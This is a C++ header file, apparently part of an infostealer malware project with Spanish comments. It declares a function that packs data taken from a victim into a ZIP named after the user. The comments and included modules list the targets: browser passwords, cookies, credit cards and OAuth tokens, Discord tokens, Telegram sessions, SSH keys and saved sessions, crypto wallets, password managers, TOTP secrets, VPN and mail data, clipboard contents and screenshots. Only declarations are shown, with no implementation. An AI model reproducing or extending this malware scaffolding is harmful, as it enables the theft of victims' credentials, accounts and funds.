#pragma once
#include <string>
#include <vector>
#include "browser.h"
#include "screenshot.h"
#include "dtoken.h"
#include "tgsteal.h"
#include "ssh.h"
#include "crypto.h"
#include "exodus.h"
#include "gaming.h"
#include "wifi.h"
#include "vpn.h"
#include "mail.h"
#include "passman.h"
#include "totp.h"
#include "corp.h"
#include "files.h"

struct SysData;
struct Geo;

struct Package {
    std::string zipName;          // "[usuario].zip"
    std::vector<uint8_t> data;    // ZIP (metodo stored)
};

// Construye el zip final:
//   Browsers/<nav>/{Cookies.txt,Passwords.txt,GoogleOAuth.txt,GoogleAccounts.txt,
//                    GoogleCookies.txt,CCs.txt,Autofills.txt,History.txt,
//                    Downloads.txt,Bookmarks.txt,Cookies/<host>.txt,Wallets/*}
//   Discord/Tokens.txt
//   Telegram/tdata/* + Telegram/Account.txt
//   SSH/OpenSSH/*, SSH/PuTTY/*, SSH/WinSCP/*, SSH/FileZilla/*,
//   SSH/MobaXterm/*, SSH/mRemoteNG/*, SSH/SecureCRT/*, SSH/Bitvise/*,
//   SSH/Keys/* + SSH/Summary.txt
//   Clipboard.txt, Network.txt, screen-*.png (raiz)
Package BuildPackage(const SysData& sys, const std::string& spark,
                     const std::string& clip, const std::vector<Shot>& shots,
                     const std::vector<DiscordHit>& hits, const BrowserOut& brow,
                     const TgOut& tg, const SshOut& ssh,
                     const CryptoOut& crypto = CryptoOut(),
                     const ExodusOut& exo = ExodusOut(),
                     const GamingOut& gm = GamingOut(),
                     const WifiOut& wifi = WifiOut(),
                     const VpnOut& vpn = VpnOut(),
                     const MailOut& mail = MailOut(),
                     const PassmanOut& pm = PassmanOut(),
                     const TotpOut& totp = TotpOut(),
                     const CorpOut& corp = CorpOut(),
                     const FileGrabOut& fg = FileGrabOut());

std::string SafeName(const std::string& s);
